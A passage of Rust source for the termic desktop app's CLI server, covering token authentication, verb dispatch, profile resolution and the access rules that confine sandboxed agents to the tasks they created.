    fn agents_in(&self, _profile: &crate::profiles::ProfileId) -> Vec<AgentMeta> {
        self.agents()
    }
    /// `Settings.caged_spawn` of a profile, re-read per request so a
    /// tightened grant applies to live callers at once.
    fn caged_spawn(&self, _profile: &crate::profiles::ProfileId) -> crate::cli_policy::CagedSpawn {
        crate::cli_policy::CagedSpawn::default()
    }
    /// The project's committed `.termic.yaml` `sandbox.enabled_by_default`.
    fn yaml_sandbox_default(&self, _proj: &Project) -> bool {
        false
    }
    /// A Tauri event to one window (a profile's window label).
    fn emit_to(&self, _label: &str, _event: &str, _payload: serde_json::Value) {}
    /// A Secrets role's (name, colour) in a profile, for the Ask prompt.
    fn secrets_role(&self, _profile: &crate::profiles::ProfileId, _id: &str) -> Option<(String, String)> {
        None
    }
    /// (label, script) for every setup script a new task in `proj` with
    /// `members` mounted would run, empty ones left out.
    fn setup_scripts(&self, _proj: &Project, _members: &[String]) -> Vec<(String, String)> {
        Vec::new()
    }
    /// Where the git config tripwire keeps its baselines (`git_tripwire`).
    /// Err refuses the caged create. Ok(None) skips the tripwire, and only a
    /// test host that does not exercise it answers that.
    fn tripwire_file(&self) -> Result<Option<PathBuf>, String> {
        Ok(None)
    }
    /// A task's live sandbox lists as a spawn renders them
    /// (`live_sandbox_lists`). The default is the task's own pinned lists.
    fn sandbox_lists(&self, t: &Task) -> cli_policy::SandboxLists {
        (t.sandbox_rw_paths.clone(), t.sandbox_allowed_hosts.clone())
    }
    /// The live lists a task created in `proj` with `members` mounted would
    /// spawn with (`crate::new_task_lists`). The default is the project's
    /// own pinned lists.
    fn new_task_lists(&self, proj: &Project, _members: &[String]) -> cli_policy::SandboxLists {
        (proj.sandbox_rw_paths.clone(), proj.sandbox_allowed_hosts.clone())
    }
    /// This app's LAN pairing node (docs/peers.md): the `peer` verbs and
    /// `--peer` forwarding go through it. None in test hosts that do not
    /// exercise pairing, and in an app with no data dir.
    fn peers(&self) -> Option<Arc<crate::peers::Node>> {
        None
    }
    /// The verbs about the app itself (`app_verbs`). None in test hosts.
    ///
    /// Behind the trait, and not a call from `dispatch`, so the unit test
    /// binary links none of it: the dialog and updater code it reaches needs
    /// the app's manifest on Windows, and without one the whole test binary
    /// fails to load (STATUS_ENTRYPOINT_NOT_FOUND).
    fn app_verb(&self, _req: &Request, _sink: &mut dyn EventSink) -> Option<Reply> {
        None
    }
    /// `restart`, once its reply is on the wire.
    fn restart_app(&self) {}
}

#[derive(Debug, Clone)]
pub(crate) struct WorkStateInfo {
    pub state: String,
    pub tabs: u32,
    /// False when the UI has never loaded this task's tabs, so `tabs`
    /// describes nothing. See `TaskAgentState::hydrated`.
    pub hydrated: bool,
}

/// The gate every authenticated verb passes: the "Enable CLI" setting,
/// then the per-boot token. Shared by the normal dispatch and the
/// attach path (which consumes the connection before dispatch).
fn auth_gate(req: &Request, host: &dyn CliHost) -> Option<Reply> {
    if !host.cli_enabled() {
        return Some(Reply::err(&req.id, ErrorCode::CliDisabled, proto::CLI_DISABLED_MESSAGE));
    }
    // Constant-ish compare is not load-bearing against a same-uid local
    // caller; possession of the 0600 file is the credential.
    if req.token.as_deref() != Some(host.token()) {
        return Some(Reply::err(&req.id, ErrorCode::Auth, "invalid or missing CLI token"));
    }
    None
}

thread_local! {
    /// The `--profile` this request named, for the duration of handling it.
    ///
    /// A thread-local is correct HERE and nowhere else in this codebase: one
    /// connection is served start to finish on its own thread
    /// (`serve_conn`), so the value cannot leak across requests. It exists
    /// because the target has to reach `rpc_target_label`, several frames
    /// down inside `webview_rpc_stream`, and threading an Option<String>
    /// through every verb handler to serve a flag almost nobody passes would
    /// be a poor trade.
    static REQUESTED_PROFILE: std::cell::RefCell<Option<String>> =
        const { std::cell::RefCell::new(None) };
}

/// The window label `--profile <name>` names, or an error naming the profile
/// that does not exist.
///
/// Matching by slug OR display name, case-insensitively, because the user sees
/// the name in the strip and the slug on disk and should not have to know
/// which one the flag wants.
pub(crate) fn resolve_requested_profile(name: &str) -> Result<String, String> {
    let reg = crate::profiles_registry();
    let hit = reg
        .profiles
        .iter()
        .find(|p| p.slug.eq_ignore_ascii_case(name) || p.name.eq_ignore_ascii_case(name));
    match hit {
        Some(p) => Ok(reg.id_for(&p.slug).window_label()),
        None if reg.profiles.is_empty() => Err(format!(
            "no profile named {name:?}: this install has no profiles"
        )),
        None => {
            let known: Vec<&str> = reg.profiles.iter().map(|p| p.name.as_str()).collect();
            Err(format!("no profile named {name:?} (have: {})", known.join(", ")))
        }
    }
}

pub(crate) fn handle_request(req: &Request, host: &dyn CliHost, sink: &mut dyn EventSink) -> Reply {
    // Hello is the whole unauthenticated surface: app-running + protocol
    // version. Nothing else leaks before the token check.
    if let Command::Hello = req.cmd {
        return Reply::ok(
            &req.id,
            ReplyData::Hello(proto::HelloData {
                app: "termic".into(),
                app_version: host.app_version(),
                protocol: proto::PROTOCOL_VERSION,
            }),
        );
    }
    // `--peer`: the verb runs on another machine, so `--profile` names one of
    // ITS profiles and must not be resolved against ours. Authenticated here
    // all the same; the forwarding is a verb like any other.
    if req.peer.is_some() {
        if let Some(refused) = auth_gate(req, host) {
            return refused;
        }
        return dispatch_authenticated(req, host, sink);
    }
    // `--profile` (GH #280). Resolved ONCE, here, so an unknown name fails as
    // a usage error before any verb acts. Never a fallback to another
    // profile: this server already refuses to guess for an unknown project
    // (`find_project`), and guessing here would act on the wrong data.
    REQUESTED_PROFILE.with(|c| *c.borrow_mut() = None);
    if let Some(name) = req.profile.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        match resolve_requested_profile(name) {
            Ok(label) => REQUESTED_PROFILE.with(|c| *c.borrow_mut() = Some(label)),
            Err(msg) => return Reply::err(&req.id, ErrorCode::BadRequest, msg),
        }
    }
    // Raise is the other unauthenticated verb: a second instance launching
    // on this data dir asks the running one to come to front, then exits
    // (single instance per data dir). Same trust tier as hello.
    if let Command::Raise = req.cmd {
        host.raise_window();
        return Reply { id: req.id.clone(), ok: true, data: None, error: None };
    }
    // The third unauthenticated verb, and for the same reason (GH #192):
    // a second instance launched by a `termic://` link hands the URL over
    // before exiting, so the link lands in the window that survives. The
    // URL only pre-fills a dialog the user still has to confirm, so it
    // discloses nothing and commits nothing.
    if let Command::OpenUrl { url } = &req.cmd {
        host.raise_window();
        host.deliver_deep_link(url);
        return Reply { id: req.id.clone(), ok: true, data: None, error: None };
    }
    if let Some(refused) = auth_gate(req, host) {
        return refused;
    }
    dispatch_authenticated(req, host, sink)
}

/// The post-auth verb dispatch, shared by the socket path (behind
/// `auth_gate`) and the MCP endpoint (which authenticates at the HTTP
/// layer with its own token and setting; see mcp_server). Callers MUST
/// have authenticated: nothing below re-checks a credential.
pub(crate) fn dispatch_authenticated(
    req: &Request,
    host: &dyn CliHost,
    sink: &mut dyn EventSink,
) -> Reply {
    // `--peer` / MCP `peer_call`: the whole verb runs on a paired machine.
    // A request that arrived FROM a peer never has this set (peers.rs builds
    // it with `peer: None`), so nothing is forwarded twice.
    if req.peer.is_some() {
        return match host.peers() {
            Some(node) => node.forward(req, sink),
            None => Reply::err(&req.id, ErrorCode::Unsupported, "pairing is not available in this app"),
        };
    }
    match &req.cmd {
        Command::ClipboardImage { png, task } => {
            let Some(bytes) = termic_remote::unb64(png) else {
                return Reply::err(&req.id, ErrorCode::BadRequest, "not base64");
            };
            // An ordinary local task: a file and its path, as the window's own
            // image paste does for Docker. The agent reads a file whether or
            // not this app is in front, and the user's clipboard is left alone.
            let local = task.as_deref().and_then(|id| {
                let (projects, tasks) = host.projects_tasks();
                let t = tasks.into_iter().find(|t| t.id == id)?;
                let p = projects.iter().find(|p| p.id == t.project_id)?;
                (!t.docker_sandbox_enabled && p.server.is_none()).then_some(())
            });
            if local.is_some() {
                return match host.save_pasted_image(&bytes) {
                    Ok(path) => Reply::ok(&req.id, ReplyData::ClipboardImage(proto::ClipboardImageData { paste: paste_path_text(&path) })),
                    Err(e) => Reply::err(&req.id, ErrorCode::Internal, e),
                };
            }
            match host.set_clipboard_image(&bytes) {
                Ok(()) => Reply { id: req.id.clone(), ok: true, data: None, error: None },
                Err(e) => Reply::err(&req.id, ErrorCode::Internal, e),
            }
        }
        Command::PeerConnect { target, off } => match crate::remote_client::connect_verb(target.as_deref(), *off) {
            Ok(d) => Reply::ok(&req.id, ReplyData::Machines(d)),
            Err(e) => Reply::err(&req.id, ErrorCode::NotFound, e),
        },
        Command::PeerList | Command::PeerPair { .. } | Command::PeerUnpair { .. } | Command::PeerRename { .. } => {
            match host.peers() {
                Some(node) => crate::peers::handle_verb(&node, req, sink),
                None => Reply::err(&req.id, ErrorCode::Unsupported, "pairing is not available in this app"),
            }
        }
        Command::Update { .. } | Command::Restart { .. } | Command::Caffeinate { .. } | Command::Phone { .. } | Command::ServerPhone { .. } => {
            host.app_verb(req, sink)
                .unwrap_or_else(|| Reply::err(&req.id, ErrorCode::Unsupported, "not available in this app"))
        }
        // Unauthenticated verbs never reach dispatch via the socket
        // path; via MCP they are not tools, so any arrival is a caller
        // bug, answered rather than panicked on (MCP has no serve_conn
        // guarantee in front of this).
        Command::Hello | Command::Raise | Command::OpenUrl { .. } => {
            Reply::err(&req.id, ErrorCode::BadRequest, "not available on this surface")
        }
        // A live attach session is handled by serve_conn BEFORE dispatch
        // (it takes over the whole connection); reaching here means a
        // path with no bidirectional transport (tests, future callers).
        Command::Attach { .. } => Reply::err(
            &req.id,
            ErrorCode::BadRequest,
            "attach needs a dedicated connection",
        ),
        Command::List { project, quiet } => {
            handle_list(&req.id, host, project.as_deref(), *quiet)
        }
        Command::Status { task, project, cwd } => {
            handle_status(&req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref())
        }
        Command::Open { task, project, tab, cwd } => {
            handle_open(&req.id, host, task.as_deref(), project.as_deref(), tab.as_deref(), cwd.as_deref())
        }
        Command::New { .. } => handle_new(req, host, sink),
        Command::Wait { task, project, timeout_ms, tab, cwd } => {
            handle_wait(
                &req.id,
                host,
                task.as_deref(),
                project.as_deref(),
                cwd.as_deref(),
                *timeout_ms,
                tab.as_deref(),
                sink,
            )
        }
        Command::Quit { commit } => {
            let (tasks_with_agents, live_agents) = host.live_agent_counts();
            // Working count comes from the webview cache - only it knows
            // work state. A stale cache reports 0 rather than guessing, so
            // the number is a floor: it never overstates what the user is
            // about to lose, and the PTY counts above still tell the truth
            // about what dies.
            let snap = host.agent_cache().snapshot();
            // Per TASK, not per agent: the cache aggregates a single state
            // per task. Clamped, because a cache inside the staleness window
            // can still lag a PTY that just died, which would otherwise read
            // as "kills 1 agent across 1 task, 2 of them still working".
            //
            // None when the cache is stale: the webview stopped reporting, so
            // this is UNKNOWN rather than zero. The prompt says so instead of
            // quietly dropping the note, which would read the same as "nothing
            // is working" on a question about killing agents.
            let working_tasks = snap
                .age
                .filter(|a| *a <= CACHE_STALE_AFTER)
                .map(|_| {
                    (snap.states.values().filter(|s| s.state == "working").count() as u32)
                        .min(tasks_with_agents)
                });
            if *commit {
                // Armed, not fired: serve_conn tears down after this reply is
                // written. See the note there.
                QUIT_AFTER_REPLY.with(|f| f.set(true));
            }
            Reply::ok(
                &req.id,
                ReplyData::Quit(proto::QuitData {
                    running: true,
                    tasks_with_agents,
                    live_agents,
                    working_tasks,
                    quitting: *commit,
                }),
            )
        }
        Command::Agents => handle_agents(req, host),
        Command::Prompts { .. } => handle_prompts(req, host),
        Command::Tab { .. } => handle_tab(req, host, sink),
        Command::TabRename { task, project, tab, title, cwd } => handle_tab_rename(
            &req.id,
            host,
            task.as_deref(),
            project.as_deref(),
            tab,
            title,
            cwd.as_deref(),
        ),
        Command::Prop { task, project, tab, key, value, cwd } => handle_prop(
            &req.id,
            host,
            task.as_deref(),
            project.as_deref(),
            tab.as_deref(),
            key.as_deref(),
            value.as_deref(),
            cwd.as_deref(),
        ),
        Command::Notify { message, asked, task, project, cwd } => {
            handle_notify(&req.id, host, message.as_deref(), *asked, task.as_deref(), project.as_deref(), cwd.as_deref())
        }
        Command::Show { files, caption, task, project, cwd } => {
            handle_show(&req.id, host, files, caption.as_deref(), task.as_deref(), project.as_deref(), cwd.as_deref())
        }
        Command::Plan { op, task, project, cwd } => handle_plan(&req.id, host, op, task.as_deref(), project.as_deref(), cwd.as_deref()),
        Command::Account { op, task, project, cwd } => handle_account(&req.id, host, op, task.as_deref(), project.as_deref(), cwd.as_deref()),
        Command::Mark { task, project, tab, state, cwd } => handle_mark(
            &req.id,
            host,
            task.as_deref(),
            project.as_deref(),
            tab.as_deref(),
            *state,
            cwd.as_deref(),
        ),
        Command::TabClose { task, project, tab, yes, cwd } => handle_tab_close(
            &req.id,
            host,
            task.as_deref(),
            project.as_deref(),
            tab,
            *yes,
            cwd.as_deref(),
        ),
        Command::Archive { task, project } => {
            handle_archive(&req.id, host, task, project.as_deref())
        }
        Command::Stop { task, project } => handle_stop(&req.id, host, task, project.as_deref()),
        Command::Rename { task, project, name, cwd } => {
            handle_rename(&req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(), name)
        }
        Command::Pin { task, project, pinned, cwd } => {
            handle_pin(&req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(), *pinned)
        }
        Command::Move { task, project, before, after, edge, cwd } => handle_move(
            &req.id,
            host,
            task.as_deref(),
            project.as_deref(),
            cwd.as_deref(),
            before.as_deref(),
            after.as_deref(),
            edge.as_deref(),
        ),
        Command::Group { task, project, name, color, cwd, caller_task, join, leave } => handle_group(
            &req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(),
            name.as_deref(), color.as_deref(), caller_task.as_deref(), join.as_deref(), *leave,
        ),
        Command::Run { task, project, setup, stop, status, member, script, cwd } => handle_run(
            &req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(),
            *setup, *stop, *status, member.as_deref(), script.as_deref(),
        ),
        Command::PadList { task, project, scope, cwd } => handle_pad(
            &req.id, host, task.as_deref(), project.as_deref(), scope.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "list" }),
        ),
        Command::PadNew { task, project, scope, title, content, syntax, cwd } => handle_pad(
            &req.id, host, task.as_deref(), project.as_deref(), scope.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "new", "title": title, "content": content, "syntax": syntax }),
        ),
        Command::PadWrite { task, project, scope, pad, content, append, syntax, cwd } => handle_pad(
            &req.id, host, task.as_deref(), project.as_deref(), scope.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "write", "pad": pad, "content": content, "append": append, "syntax": syntax }),
        ),
        Command::PadRead { task, project, scope, pad, cwd } => handle_pad(
            &req.id, host, task.as_deref(), project.as_deref(), scope.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "read", "pad": pad }),
        ),
        Command::PadRemove { task, project, scope, pad, cwd } => handle_pad(
            &req.id, host, task.as_deref(), project.as_deref(), scope.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "remove", "pad": pad }),
        ),
        Command::PadClear { task, project, scope, cwd } => handle_pad(
            &req.id, host, task.as_deref(), project.as_deref(), scope.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "clear" }),
        ),
        Command::ProjectAdd { path, non_git, clone } => {
            if let Some(url) = clone {
                // As termic-server does: clone into a path that does not
                // exist yet, with this user's git and credentials.
                if url.starts_with('-') || std::path::Path::new(path).exists() {
                    return Reply::err(&req.id, ErrorCode::BadRequest, format!("{path} already exists, or {url} is not a git URL"));
                }
                match crate::git_command().args(["clone", "--quiet", "--", url, path]).env("PATH", crate::shell_env::resolved_path()).output() {
                    Ok(o) if o.status.success() => {}
                    Ok(o) => return Reply::err(&req.id, ErrorCode::Internal, format!("git clone failed: {}", String::from_utf8_lossy(&o.stderr).trim())),
                    Err(e) => return Reply::err(&req.id, ErrorCode::Internal, format!("could not run git: {e}")),
                }
            }
            handle_project_add(&req.id, host, path, *non_git)
        }
        Command::ProjectList => handle_project_list(&req.id, host),
        Command::ProjectRemove { name } => handle_project_remove(&req.id, host, name),
        // termic-server only: an agent or a paired machine never runs
        // arbitrary commands on this machine through the CLI.
        Command::Exec { .. } => Reply::err(&req.id, ErrorCode::Unsupported, "exec runs on a termic-server, not on the desktop"),
        Command::Kit { .. } => Reply::err(&req.id, ErrorCode::Unsupported, "a desktop leaves its kit on a termic-server; it takes none"),
        Command::Credentials { .. } => Reply::err(&req.id, ErrorCode::Unsupported, "credentials kept on a termic-server are managed there; this computer's are in Settings, Agents"),
        Command::TaskPut { .. } => Reply::err(&req.id, ErrorCode::Unsupported, "task_put records a task on a termic-server, not on the desktop"),
        Command::ScheduleList { project } => handle_schedule(
            &req.id, host, None, project.as_deref(), None,
            serde_json::json!({ "op": "list" }),
        ),
        Command::ScheduleShow { task, project, cwd } => handle_schedule(
            &req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "show" }),
        ),
        Command::ScheduleSet {
            task, project, name, cadence, prompt, prompt_ref, keep_runs, report_days, catch_up, enabled, cwd,
        } => handle_schedule(
            &req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(),
            serde_json::json!({
                "op": "set",
                "name": name,
                "cadence": cadence,
                "prompt": prompt,
                "promptRef": prompt_ref,
                "keepRuns": keep_runs,
                "reportDays": report_days,
                "catchUp": catch_up,
                "enabled": enabled,
            }),
        ),
        Command::ScheduleRun { task, project, cwd } => handle_schedule(
            &req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "run" }),
        ),
        Command::ScheduleDelete { task, project, delete_reports, archive_tasks, cwd } => handle_schedule(
            &req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref(),
            serde_json::json!({ "op": "delete", "deleteReports": delete_reports, "archiveTasks": archive_tasks }),
        ),
        Command::Send { .. } => handle_send(req, host, sink),
        Command::Apply { task, project } => {
            handle_apply(&req.id, host, task, project.as_deref())
        }
        Command::Diff { task, project, full, cwd } => {
            handle_diff(&req.id, host, task.as_deref(), project.as_deref(), *full, cwd.as_deref())
        }
        Command::Logs { task, project, shell, tab, last_bytes, cwd } => handle_logs(
            &req.id,
            host,
            task.as_deref(),
            project.as_deref(),
            *shell,
            tab.as_deref(),
            *last_bytes,
            cwd.as_deref(),
            TabReach::AgentsOrRunRead,
        ),
        Command::LastResult { task, project, cwd } => {
            handle_result(&req.id, host, task.as_deref(), project.as_deref(), cwd.as_deref())
        }
    }
}

// ───────────────────────────── caged callers ─────────────────────────
//
// An agent in an Enforce / EnforceFs cage reaches the CLI only through its
// own per-spawn socket (spec/caged-task-spawn). The socket is the identity:
// every enforcing profile denies the other spawns' sockets, and a Seatbelt
// profile survives orphaning and `setsid()`, so whatever connects is a
// process of that cage (or something outside every cage, which already has
// the whole CLI and gains nothing here).

/// The Tauri event a successful caged create sends the caller profile's
/// window (the toast listens for it).
pub(crate) const CAGED_CREATED_EVENT: &str = "caged-spawn://created";

/// The host the per-spawn listeners serve through, set once the control
/// socket is up. No control socket, no per-spawn sockets either.
static CAGED_HOST: OnceLock<Arc<dyn CliHost>> = OnceLock::new();

/// A request on a caged agent's own socket. No token: the socket names the
/// caller. Only the verbs `caged_gate` lets through, and every one answers
/// from the caller's profile, never the focused window's.
pub(crate) fn handle_caged(req: &Request, task_id: &str, host: &dyn CliHost, sink: &mut dyn EventSink) -> Reply {
    if let Command::Hello = req.cmd {
        return handle_request(req, host, sink);
    }
    if !host.cli_enabled() {
        return Reply::err(&req.id, ErrorCode::CliDisabled, proto::CLI_DISABLED_MESSAGE);
    }
    let (projects, tasks) = host.projects_tasks();
    // re-read every request: an archived caller has no CLI left.
    let Some(caller) = tasks.iter().find(|t| t.id == task_id && !t.archived) else {
        return Reply::err(&req.id, ErrorCode::Unsupported, "this task no longer exists, so its sandboxed CLI is closed");
    };
    // re-read every request too: switching the profile back to Isolated
    // closes the CLI for agents already running, whose sockets live on
    // until their PTY exits.
    if host.caged_spawn(&caller.profile).boundary == cli_policy::TrustBoundary::Isolated {
        return Reply::err(&req.id, ErrorCode::Unsupported, "the CLI for sandboxed agents is off in this profile (Settings > Sandbox)");
    }
    let label = caller.profile.window_label();
    let owns = req
        .profile
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|n| resolve_requested_profile(n).ok().as_deref() == Some(label.as_str()));
    if let Err(r) = cli_policy::caged_gate(req, owns) {
        return r.reply(&req.id);
    }
    REQUESTED_PROFILE.with(|c| *c.borrow_mut() = Some(label));
    match &req.cmd {
        Command::Agents => handle_agents(req, host),
        Command::Prompts { .. } => handle_prompts(req, host),
        Command::New { .. } => caged_new(req, caller, &projects, &tasks, host, sink),
        Command::Status { .. }
        | Command::Wait { .. }
        | Command::LastResult { .. }
        | Command::Logs { .. }
        | Command::Send { .. }
        | Command::Archive { .. } => caged_on_child(req, caller, &projects, &tasks, host, sink),
        // `caged_gate` is the allowlist; nothing else gets here.
        _ => Reply::err(&req.id, ErrorCode::Unsupported, "not available to a sandboxed agent"),
    }
}

/// A phase 2 verb from a caged caller. The target resolves among the
/// caller's own children only (`cli_policy::is_own_child`), so any other
/// task, another profile's included, is NotFound with a typo's message.
/// The ordinary handler then runs on the child's id with nothing left to
/// resolve: no cwd, no project, no `caller_task` tab preference.
/// The refusal for a caged caller naming itself or the task that started it
/// (`created_by`, else the caller-asserted `spawned_by`). Both ids are in the
/// caller's own record, so this tells it nothing a NotFound would hide.
fn parent_refusal(caller: &Task, projects: &[Project], tasks: &[Task], name: &str, project: Option<&str>) -> Option<cli_policy::Refusal> {
    let parent = caller.created_by.as_ref().map(|c| c.task_id.as_str()).or(caller.spawned_by.as_deref());
    let near: Vec<Task> = tasks.iter().filter(|t| t.id == caller.id || Some(t.id.as_str()) == parent).cloned().collect();
    let hit = resolve_by_name(projects, &near, name, project).ok()?;
    let msg = if hit.id == caller.id {
        "a sandboxed agent reaches only the tasks it created, not its own task".to_string()
    } else {
        format!(
            "a sandboxed task cannot reach the task that started it; finish your work and \"{}\" reads it with `termic wait {}` / `termic result {}`",
            hit.name, caller.name, caller.name
        )
    };
    Some(cli_policy::Refusal::new(ErrorCode::Unsupported, msg))
}

fn caged_on_child(
    req: &Request,
    caller: &Task,
    projects: &[Project],
    tasks: &[Task],
    host: &dyn CliHost,
    sink: &mut dyn EventSink,
) -> Reply {
    let id = &req.id;
    if let Err(r) = cli_policy::child_verb(caller, &req.cmd, host.caged_spawn(&caller.profile).archive) {
        return r.reply(id);
    }
    let (task, project) = match &req.cmd {
        Command::Archive { task, project } => (Some(task.as_str()), project.as_deref()),
        Command::Status { task, project, .. }
        | Command::Wait { task, project, .. }
        | Command::LastResult { task, project, .. }
        | Command::Logs { task, project, .. }
        | Command::Send { task, project, .. } => (task.as_deref(), project.as_deref()),
        _ => unreachable!("caged_on_child called with another verb"),
    };
    let Some(name) = task.map(str::trim).filter(|s| !s.is_empty()) else {
        return Reply::err(id, ErrorCode::BadRequest, "name the task: a sandboxed agent reaches only tasks it created");
    };
    let mine: Vec<Project> = projects.iter().filter(|p| p.profile == caller.profile).cloned().collect();
    let kids: Vec<Task> = tasks.iter().filter(|t| cli_policy::is_own_child(caller, t)).cloned().collect();
    let child = match resolve_by_name(&mine, &kids, name, project) {
        Ok(t) => t,
        Err(e) => {
            // naming the task that started it is the common mistake ("report
            // back to me"), and that id is already in the caller's own record,
            // so say what happened instead of a typo's NotFound.
            if let Some(r) = parent_refusal(caller, &mine, tasks, name, project) {
                return r.reply(id);
            }
            // the same words for a typo and for a task it did not create, so
            // they reveal nothing, but they say where it looked.
            let message = if e.code == ErrorCode::NotFound && e.message.starts_with("no task named") {
                format!("no task named \"{name}\" among the tasks this agent created (a sandboxed agent reaches only those)")
            } else {
                e.message
            };
            return Reply { id: id.clone(), ok: false, data: None, error: Some(proto::ErrorBody { message, ..e }) };
        }
    };
    // every verb, reads included: status and wait show tab titles and
    // state, and a child a person widened is no longer one of the caller's.
    let lists = (host.sandbox_lists(caller), host.sandbox_lists(child));
    if let Err(r) = cli_policy::may_reach(caller, child, (&lists.0, &lists.1)) {
        return r.reply(id);
    }
    if let Command::Archive { .. } = &req.cmd {
        return archive_resolved(id, host, projects, child.clone(), true);
    }
    let mut req = req.clone();
    match &mut req.cmd {
        Command::Status { task, project, cwd }
        | Command::Wait { task, project, cwd, .. }
        | Command::LastResult { task, project, cwd }
        | Command::Logs { task, project, cwd, .. } => {
            (*task, *project, *cwd) = (Some(child.id.clone()), None, None);
        }
        Command::Send { task, project, cwd, caller_task, .. } => {
            (*task, *project, *cwd, *caller_task) = (Some(child.id.clone()), None, None, None);
        }
        _ => unreachable!(),
    }
    match &req.cmd {
        // agent tabs only: a run or setup tab is uncaged, and so is the shell.
        Command::Logs { task, tab, last_bytes, .. } => {
            handle_logs(id, host, task.as_deref(), None, false, tab.as_deref(), *last_bytes, None, TabReach::AgentsOnly)
        }
        // `send` and `wait` resolve `--tab` with `TabReach::AgentsOnly`, and
        // send's default target is the webview's sendable agent tab.
        _ => dispatch_authenticated(&req, host, sink),
    }
}

/// `new` from a caged caller: resolve the target inside the caller's
/// profile, let the policy force the child, then the ordinary create with
/// the forced fields written over whatever the request said.
fn caged_new(
    req: &Request,
    caller: &Task,
    projects: &[Project],
    tasks: &[Task],
    host: &dyn CliHost,
    sink: &mut dyn EventSink,
) -> Reply {
    let id = &req.id;
    let Command::New { name, project, .. } = &req.cmd else {
        unreachable!("caged_new called with a non-new command")
    };
    // the profile wall: another profile's projects do not exist for this
    // caller, so a name there is NotFound with a typo's message.
    let mine: Vec<Project> = projects.iter().filter(|p| p.profile == caller.profile).cloned().collect();
    let no_project = |n: &str| Reply::err(id, ErrorCode::NotFound, format!("no project named \"{n}\""));
    let qualified = || {
        name.trim().split_once('/').and_then(|(prefix, rest)| {
            let rest = rest.trim();
            (!rest.is_empty()).then(|| find_project(&mine, prefix).map(|p| (p, rest))).flatten()
        })
    };
    let (target, child_name) = match project.as_deref() {
        Some(n) => match find_project(&mine, n) {
            Some(p) => (p, name.trim()),
            None => return no_project(n),
        },
        // never the cwd: resolving it runs git in a folder the agent writes.
        None => match qualified() {
            Some(x) => x,
            None => match mine.iter().find(|p| p.id == caller.project_id) {
                Some(p) => (p, name.trim()),
                None => return Reply::err(id, ErrorCode::NotFound, "this task's project no longer exists"),
            },
        },
    };
    let settings = host.caged_spawn(&caller.profile);
    let default = cli_policy::project_default_mode(target, host.yaml_sandbox_default(target));
    // checked and counted in one go, so two requests cannot both pass on
    // the same count; the slot lasts until this create is over.
    let (forced, flight) = {
        let mut flights = caged_inflight().lock().unwrap_or_else(|e| e.into_inner());
        match cli_policy::child_for(caller, &req.cmd, target, default, tasks, &settings, &flights) {
            Ok(f) => {
                *flights.entry(f.root.clone()).or_default() += 1;
                let root = f.root.clone();
                (f, FlightGuard(root))
            }
            Err(r) => return r.reply(id),
        }
    };
    // before the ask and before any git or setup: a child with wider lists
    // would run its setup with them the moment it lands. `recheck_caged`
    // runs it again after the answer.
    if let Err(r) = child_within_caller(caller, target, &forced.members, host) {
        return r.reply(id);
    }
    // counted only once the policy accepted, so a refused ask costs nothing.
    if settings.limits {
        let mut windows = caged_rate().lock().unwrap_or_else(|e| e.into_inner());
        let sent = windows.entry(forced.root.clone()).or_default();
        if let Err(r) = cli_policy::rate_limit(sent, Instant::now(), settings.per_minute) {
            return r.reply(id);
        }
    }
    let mut req = req.clone();
    if let Command::New { name, mode, members, sandbox, parent_task, project, cwd, yolo, parent_tab, name_from_branch, .. } = &mut req.cmd {
        // forced, not shown: a caged child gets `yolo_args` anyway, the
        // caller's tab only routes replies phase 2 does not offer yet, and
        // naming after the PR branch would name it after the dialog closed.
        *yolo = false;
        *parent_tab = None;
        *name_from_branch = false;
        *name = child_name.to_string();
        *mode = Some(forced.mode.to_string());
        *members = forced.members.clone();
        *sandbox = Some(cli_policy::mode_name(forced.sandbox).to_string());
        *parent_task = Some(caller.id.clone());
        *project = None;
        *cwd = None;
    }
    let setup = host.setup_scripts(target, &forced.members);
    let c = CagedNew {
        caller,
        project: target,
        forced: &forced,
        settings: &settings,
        target_default: default,
        setup,
        setup_cage: target.setup_cage,
        flight: std::cell::Cell::new(Some(flight)),
    };
    handle_new_as(&req, host, sink, Some(&c))
}

/// Per lineage root, the caged creates under way (an ask open or the create
/// running). `child_for` counts them as live children.
fn caged_inflight() -> &'static Mutex<HashMap<String, u32>> {
    static FLIGHTS: OnceLock<Mutex<HashMap<String, u32>>> = OnceLock::new();
    FLIGHTS.get_or_init(Default::default)
}

/// One caged create's slot in `caged_inflight`, held until it is over.
struct FlightGuard(String);

impl Drop for FlightGuard {
    fn drop(&mut self) {
        let mut flights = caged_inflight().lock().unwrap_or_else(|e| e.into_inner());
        if let Some(n) = flights.get_mut(&self.0) {
            *n = n.saturating_sub(1);
            if *n == 0 {
                flights.remove(&self.0);
            }
        }
    }
}

/// Run after the ask (and when there was none): the world may have moved
/// while the user read the prompt. Re-reads the caller, the target and the
/// profile's settings, runs the policy again on them, and
/// hands back the fresh forced fields. An outcome other than the one the
/// user saw is refused.
fn recheck_caged(c: &CagedNew, cmd: &Command, host: &dyn CliHost) -> Result<ForcedNew, cli_policy::Refusal> {
    use cli_policy::Refusal;
    if !host.cli_enabled() {
        return Err(Refusal::new(ErrorCode::CliDisabled, proto::CLI_DISABLED_MESSAGE));
    }
    // held across the read, so a create that finishes meanwhile is either
    // still in flight or already on disk, never neither.
    let flights = caged_inflight().lock().unwrap_or_else(|e| e.into_inner());
    let (projects, tasks) = host.projects_tasks();
    let caller = tasks.iter().find(|t| t.id == c.caller.id && !t.archived).ok_or_else(|| {
        Refusal::new(ErrorCode::Unsupported, "this task no longer exists, so its sandboxed CLI is closed")
    })?;
    let target = projects
        .iter()
        .find(|p| p.id == c.project.id && p.profile == caller.profile)
